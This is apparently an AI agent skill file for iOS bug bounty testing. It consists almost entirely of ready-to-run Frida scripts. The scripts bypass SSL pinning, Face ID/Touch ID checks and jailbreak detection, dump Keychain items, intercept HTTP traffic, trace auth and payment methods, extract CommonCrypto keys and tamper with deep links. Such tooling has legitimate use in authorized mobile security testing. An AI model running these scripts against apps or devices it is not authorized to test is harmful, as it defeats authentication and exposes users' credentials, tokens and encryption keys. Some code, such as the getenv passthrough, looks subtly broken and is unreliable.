---
name: frida-playbook
description: Ready-to-fire Frida scripts for the most common iOS bug classes. Use when you need a working script immediately for: SSL pinning bypass, biometric bypass, jailbreak detection bypass, Keychain dump, token extraction, method tracing, argument tampering, and API interception on a connected iOS device.
allowed-tools:
  - Read
  - Bash
  - Task
---

# Frida iOS Bug Bounty Playbook — Ready-to-Fire Scripts

Production-ready Frida scripts for common iOS bug classes. Run against connected device:

```bash
frida -U -f <bundle-id> -l script.js --no-pause
# or attach to running process:
frida -U -n <AppName> -l script.js
```

Target: `$ARGUMENTS` (bundle ID or app name)

---

## Script 1: Universal SSL Pinning Bypass

Covers `SecTrustEvaluateWithError`, `SecTrustEvaluate`, Alamofire, TrustKit, and NSURLSession.

```javascript
// ssl_bypass.js — Universal iOS SSL Pinning Bypass
// Bypasses: SecTrustEvaluate*, NSURLSessionDelegate, Alamofire, TrustKit

'use strict';

// --- SecTrustEvaluateWithError (iOS 12+) ---
var SecTrustEvaluateWithError = Module.findExportByName('Security', 'SecTrustEvaluateWithError');
if (SecTrustEvaluateWithError) {
    Interceptor.replace(SecTrustEvaluateWithError, new NativeCallback(function(trust, error) {
        if (!error.isNull()) error.writePointer(ptr(0));
        return 1;
    }, 'bool', ['pointer', 'pointer']));
    console.log('[+] SecTrustEvaluateWithError hooked');
}

// --- SecTrustEvaluate (legacy) ---
var SecTrustEvaluate = Module.findExportByName('Security', 'SecTrustEvaluate');
if (SecTrustEvaluate) {
    Interceptor.replace(SecTrustEvaluate, new NativeCallback(function(trust, result) {
        result.writeU32(1); // kSecTrustResultProceed
        return 0;
    }, 'int', ['pointer', 'pointer']));
    console.log('[+] SecTrustEvaluate hooked');
}

// --- NSURLSession delegate override ---
if (ObjC.available) {
    // Find all classes that implement the pinning delegate method
    for (var className in ObjC.classes) {
        var cls = ObjC.classes[className];
        if (cls.respondsToSelector_('URLSession:didReceiveChallenge:completionHandler:')) {
            try {
                Interceptor.attach(cls['- URLSession:didReceiveChallenge:completionHandler:'].implementation, {
                    onEnter: function(args) {
                        var completionHandler = new ObjC.Block(args[4]);
                        var origImp = completionHandler.implementation;
                        completionHandler.implementation = function(disposition, credential) {
                            // NSURLSessionAuthChallengeUseCredential = 0
                            var cred = ObjC.classes.NSURLCredential
                                .credentialForTrust_(args[3]);
                            origImp.call(this, 0, cred);
                        };
                        console.log('[+] URLSession:didReceiveChallenge: bypassed for', className);
                    }
                });
            } catch(e) {}
        }
    }

    // --- TrustKit ---
    var trustKitClasses = Object.keys(ObjC.classes).filter(c => c.includes('TrustKit') || c.includes('TSKPinVerifier'));
    trustKitClasses.forEach(function(cls) {
        console.log('[*] TrustKit class found:', cls);
        var methods = ObjC.classes[cls].$ownMethods;
        methods.filter(m => m.includes('verify') || m.includes('Verify') || m.includes('validate')).forEach(function(m) {
            try {
                Interceptor.attach(ObjC.classes[cls][m].implementation, {
                    onLeave: function(retval) {
                        retval.replace(ptr(1));
                        console.log('[+] TrustKit', cls, m, 'bypassed');
                    }
                });
            } catch(e) {}
        });
    });
}

console.log('[ssl_bypass] All hooks installed. Proxy traffic via Burp/mitmproxy.');
```

---

## Script 2: Biometric & LocalAuthentication Bypass

```javascript
// biometric_bypass.js
'use strict';

if (ObjC.available) {
    var LAContext = ObjC.classes.LAContext;

    // Hook evaluatePolicy:localizedReason:reply:
    Interceptor.attach(
        LAContext['- evaluatePolicy:localizedReason:reply:'].implementation, {
        onEnter: function(args) {
            console.log('[*] LAContext evaluatePolicy called');
            this.replyBlock = new ObjC.Block(args[4]);
        },
        onLeave: function(retval) {
            var origImpl = this.replyBlock.implementation;
            this.replyBlock.implementation = function(success, error) {
                console.log('[+] Biometric: forcing success=YES');
                origImpl.call(this, 1, null);
            };
        }
    });

    // Hook canEvaluatePolicy:error: — always return YES
    Interceptor.attach(
        LAContext['- canEvaluatePolicy:error:'].implementation, {
        onLeave: function(retval) {
            retval.replace(ptr(1));
            console.log('[+] canEvaluatePolicy -> YES');
        }
    });

    // Hook evaluatePolicyDomainState — return empty data (no change detection)
    if (LAContext['- evaluatedPolicyDomainState']) {
        Interceptor.attach(
            LAContext['- evaluatedPolicyDomainState'].implementation, {
            onLeave: function(retval) {
                // Return empty NSData so enrollment change check always passes
                retval.replace(ObjC.classes.NSData.data());
            }
        });
    }

    console.log('[biometric_bypass] LAContext hooks installed');
}
```

---

## Script 3: Jailbreak Detection Bypass (Comprehensive)

```javascript
// jb_bypass.js — Comprehensive iOS Jailbreak Detection Bypass
'use strict';

var jailbreakPaths = [
    '/Applications/Cydia.app',
    '/Applications/Sileo.app',
    '/Library/MobileSubstrate/MobileSubstrate.dylib',
    '/bin/bash',
    '/usr/sbin/sshd',
    '/etc/apt',
    '/private/var/lib/apt/',
    '/private/var/mobile/Library/SBSettings/Themes',
    '/Library/MobileSubstrate/CydiaSubstrate',
    '/var/checkra1n.dmg',
    '/var/binpack',
];

if (ObjC.available) {
    // NSFileManager fileExistsAtPath:
    var NSFileManager = ObjC.classes.NSFileManager;
    Interceptor.attach(NSFileManager['- fileExistsAtPath:'].implementation, {
        onEnter: function(args) { this.path = ObjC.Object(args[2]).toString(); },
        onLeave: function(retval) {
            if (jailbreakPaths.some(p => this.path.includes(p))) {
                console.log('[jb_bypass] Blocked fileExistsAtPath:', this.path);
                retval.replace(ptr(0));
            }
        }
    });

    // NSFileManager fileExistsAtPath:isDirectory:
    Interceptor.attach(NSFileManager['- fileExistsAtPath:isDirectory:'].implementation, {
        onEnter: function(args) { this.path = ObjC.Object(args[2]).toString(); },
        onLeave: function(retval) {
            if (jailbreakPaths.some(p => this.path.includes(p))) {
                retval.replace(ptr(0));
            }
        }
    });

    // NSFileManager contentsOfDirectoryAtPath:error:
    Interceptor.attach(NSFileManager['- contentsOfDirectoryAtPath:error:'].implementation, {
        onEnter: function(args) { this.path = ObjC.Object(args[2]).toString(); },
        onLeave: function(retval) {
            if (jailbreakPaths.some(p => this.path.includes(p))) {
                retval.replace(ObjC.classes.NSArray.array());
            }
        }
    });
}

// Block fork() and popen() — used to detect JB via process spawning
['fork', 'popen', 'posix_spawn'].forEach(function(fn) {
    var sym = Module.findExportByName(null, fn);
    if (sym) {
        Interceptor.replace(sym, new NativeCallback(function() {
            console.log('[jb_bypass] Blocked:', fn);
            return -1;
        }, 'int', []));
    }
});

// Block stat() for jailbreak paths
var stat = Module.findExportByName(null, 'stat');
if (stat) {
    Interceptor.attach(stat, {
        onEnter: function(args) {
            this.path = args[0].readUtf8String();
        },
        onLeave: function(retval) {
            if (jailbreakPaths.some(p => this.path && this.path.includes(p))) {
                console.log('[jb_bypass] stat() blocked:', this.path);
                retval.replace(ptr(-1));
            }
        }
    });
}

// Spoof DYLD_LIBRARY_PATH and environment (used in JB detection)
var getenv = Module.findExportByName(null, 'getenv');
if (getenv) {
    Interceptor.replace(getenv, new NativeCallback(function(name) {
        var n = name.readUtf8String();
        if (n === 'DYLD_INSERT_LIBRARIES') {
            console.log('[jb_bypass] DYLD_INSERT_LIBRARIES blocked');
            return ptr(0);
        }
        return this.context.x0; // passthrough
    }, 'pointer', ['pointer']));
}

console.log('[jb_bypass] All hooks installed');
```

---

## Script 4: Keychain Dump (Runtime)

```javascript
// keychain_dump.js — Dump all Keychain items accessible at runtime
'use strict';

var SecItemCopyMatching = Module.findExportByName('Security', 'SecItemCopyMatching');
var SecItemAdd = Module.findExportByName('Security', 'SecItemAdd');

// Classes of Keychain items to enumerate
var kSecClasses = [
    ObjC.classes.NSString.stringWithString_('genp'),  // kSecClassGenericPassword
    ObjC.classes.NSString.stringWithString_('inet'),  // kSecClassInternetPassword
    ObjC.classes.NSString.stringWithString_('cert'),  // kSecClassCertificate
    ObjC.classes.NSString.stringWithString_('keys'),  // kSecClassKey
    ObjC.classes.NSString.stringWithString_('idnt'),  // kSecClassIdentity
];

// Use objection for easiest dump (recommended):
// objection> ios keychain dump

// Monitor all SecItemCopyMatching calls in real time:
Interceptor.attach(SecItemCopyMatching, {
    onEnter: function(args) {
        this.result = args[1];
        var query = new ObjC.Object(args[0]);
        console.log('[KC Query]', query.toString());
    },
    onLeave: function(retval) {
        if (retval.toInt32() === 0 && !this.result.isNull()) {
            var item = new ObjC.Object(this.result.readPointer());
            console.log('[KC Result]', item.toString());
        }
    }
});

// Monitor all SecItemAdd calls (new items being written):
if (SecItemAdd) {
    Interceptor.attach(SecItemAdd, {
        onEnter: function(args) {
            var attrs = new ObjC.Object(args[0]);
            console.log('[KC Write]', attrs.toString());
        }
    });
}

console.log('[keychain_dump] Monitoring Keychain access. Trigger app auth flows now.');
```

---

## Script 5: HTTP Traffic Interceptor (No Proxy Required)

Dumps all NSURLSession requests and responses to console — useful when the app bypasses system proxy.

```javascript
// http_intercept.js — Dump all HTTP requests/responses inline
'use strict';

if (ObjC.available) {
    // Hook dataTask completionHandler to see responses
    var NSURLSession = ObjC.classes.NSURLSession;

    // Hook -dataTaskWithRequest:completionHandler:
    Interceptor.attach(
        NSURLSession['- dataTaskWithRequest:completionHandler:'].implementation, {
        onEnter: function(args) {
            var req = ObjC.Object(args[2]);
            var url = req.URL().absoluteString().toString();
            var method = req.HTTPMethod().toString();
            var headers = req.allHTTPHeaderFields();
            console.log('\n[REQ]', method, url);
            console.log('[HDR]', headers ? headers.toString() : '{}');
            var body = req.HTTPBody();
            if (body && !body.isNil()) {
                var str = ObjC.classes.NSString.alloc()
                    .initWithData_encoding_(body, 4);
                console.log('[BOD]', str.toString());
            }

            // Wrap completion handler to capture response
            this.origHandler = new ObjC.Block(args[4]);
        },
        onLeave: function() {
            if (!this.origHandler) return;
            var saved = this.origHandler;
            var origImpl = saved.implementation;
            saved.implementation = function(data, response, error) {
                if (response) {
                    var resp = ObjC.Object(response);
                    console.log('[RSP]', resp.statusCode ? resp.statusCode() : '?',
                        resp.URL ? resp.URL().toString() : '');
                }
                if (data && !ObjC.Object(data).isNil()) {
                    var body = ObjC.classes.NSString.alloc()
                        .initWithData_encoding_(ObjC.Object(data), 4);
                    console.log('[DAT]', body.toString().substring(0, 1000));
                }
                origImpl.call(this, data, response, error);
            };
        }
    });
}

console.log('[http_intercept] Watching all NSURLSession traffic...');
```

---

## Script 6: Method Tracer — Find Hidden APIs

Automatically trace all ObjC calls matching a pattern. Useful for discovering undocumented internal APIs.

```javascript
// method_tracer.js — Trace all calls matching keyword
// Edit TRACE_PATTERNS to match your target
'use strict';

var TRACE_PATTERNS = [
    'auth', 'login', 'token', 'session', 'password',
    'pin', 'biometric', 'payment', 'purchase', 'premium',
    'admin', 'role', 'permission', 'grant', 'allow',
    'encrypt', 'decrypt', 'key', 'secret',
];

if (ObjC.available) {
    TRACE_PATTERNS.forEach(function(pattern) {
        for (var className in ObjC.classes) {
            var cls = ObjC.classes[className];
            cls.$ownMethods.forEach(function(method) {
                if (method.toLowerCase().includes(pattern)) {
                    try {
                        Interceptor.attach(cls[method].implementation, {
                            onEnter: function(args) {
                                console.log('[TRACE]', className, method);
                                // Dump first 3 ObjC args
                                for (var i = 2; i < 5; i++) {
                                    try {
                                        var o = ObjC.Object(args[i]);
                                        console.log('  arg[' + i + ']:', o.toString().substring(0, 200));
                                    } catch(e) {}
                                }
                            }
                        });
                    } catch(e) {}
                }
            });
        }
    });
}

console.log('[method_tracer] Tracing all methods matching:', TRACE_PATTERNS.join(', '));
```

---

## Script 7: Cryptographic Key Extractor

Intercepts CommonCrypto calls to extract keys, IVs, and plaintexts at the point of use.

```javascript
// crypto_intercept.js — Intercept CommonCrypto to extract keys and plaintext
'use strict';

function hexOf(ptr, len) {
    try {
        var ba = ptr.readByteArray(len);
        return Array.from(new Uint8Array(ba)).map(b => b.toString(16).padStart(2,'0')).join('');
    } catch(e) { return '(error)'; }
}

// CCCrypt — single-call interface
var CCCrypt = Module.findExportByName('libcommonCrypto.dylib', 'CCCrypt')
    || Module.findExportByName(null, 'CCCrypt');
if (CCCrypt) {
    Interceptor.attach(CCCrypt, {
        onEnter: function(args) {
            var op      = args[0].toInt32() === 0 ? 'ENCRYPT' : 'DECRYPT';
            var alg     = args[1].toInt32();  // 0=AES, 1=DES, etc.
            var options = args[2].toInt32();  // 1=ECB, 0=CBC
            var keyLen  = args[4].toInt32();
            var ivLen   = 16;
            console.log('[CCCrypt]', op, 'alg=' + alg, 'opts=' + options);
            console.log('  key(' + keyLen + '):', hexOf(args[3], keyLen));
            console.log('  iv:               ', hexOf(args[5], ivLen));
            var dataLen = args[7].toInt32();
            console.log('  data(' + dataLen + '):', hexOf(args[6], Math.min(dataLen, 64)));
        }
    });
}

// CCHmac — HMAC computation (reveals signing keys)
var CCHmac = Module.findExportByName(null, 'CCHmac');
if (CCHmac) {
    Interceptor.attach(CCHmac, {
        onEnter: function(args) {
            var keyLen = args[2].toInt32();
            console.log('[CCHmac] alg=', args[0].toInt32(), 'key:', hexOf(args[1], keyLen));
        }
    });
}

// SecRandomCopyBytes — spot weak RNG usage
var SecRandom = Module.findExportByName('Security', 'SecRandomCopyBytes');
if (SecRandom) {
    Interceptor.attach(SecRandom, {
        onEnter: function(args) {
            console.log('[SecRandom] generating', args[1].toInt32(), 'bytes');
        }
    });
}

console.log('[crypto_intercept] Watching CommonCrypto calls...');
```

---

## Script 8: Deep Link Parameter Tamper

Intercepts URL/Universal Link handling and dumps + modifies parameters.

```javascript
// deeplink_intercept.js — Intercept all URL/deep link handling
'use strict';

if (ObjC.available) {
    // UIApplication openURL:
    var UIApp = ObjC.classes.UIApplication;
    if (UIApp['- application:openURL:options:']) {
        Interceptor.attach(UIApp['- application:openURL:options:'].implementation, {
            onEnter: function(args) {
                var url = ObjC.Object(args[3]);
                console.log('[DeepLink] openURL:', url.absoluteString().toString());
                // Tamper: replace a parameter
                // var tampered = ObjC.classes.NSURL.URLWithString_('yourapp://admin?role=admin');
                // args[3] = tampered;
            }
        });
    }

    // UIApplicationDelegate application:continueUserActivity: (Universal Links)
    for (var className in ObjC.classes) {
        var cls = ObjC.classes[className];
        if (cls.respondsToSelector_('application:continueUserActivity:restorationHandler:')) {
            Interceptor.attach(
                cls['- application:continueUserActivity:restorationHandler:'].implementation, {
                onEnter: function(args) {
                    var activity = ObjC.Object(args[3]);
                    console.log('[UniversalLink] activity type:', activity.activityType().toString());
                    var url = activity.webpageURL();
                    if (url) console.log('[UniversalLink] URL:', url.absoluteString().toString());
                    var info = activity.userInfo();
                    if (info) console.log('[UniversalLink] userInfo:', info.toString());
                }
            });
        }
    }
}

console.log('[deeplink_intercept] Watching all URL/Universal Link handlers...');
```

---

## Quick Reference

| Bug Class | Script | objection alternative |
|-----------|--------|-----------------------|
| SSL Pinning | Script 1 | `objection> ios sslpinning disable` |
| Biometric bypass | Script 2 | `objection> ios ui biometric_bypass` |
| Jailbreak detection | Script 3 | `objection> ios jailbreak disable` |
| Keychain dump | Script 4 | `objection> ios keychain dump` |
| HTTP traffic | Script 5 | Burp + system proxy |
| Find methods | Script 6 | `objection> ios hooking watch class X` |
| Crypto key extraction | Script 7 | `frida-trace -i 'CC*'` |
| Deep link intercept | Script 8 | Manual |
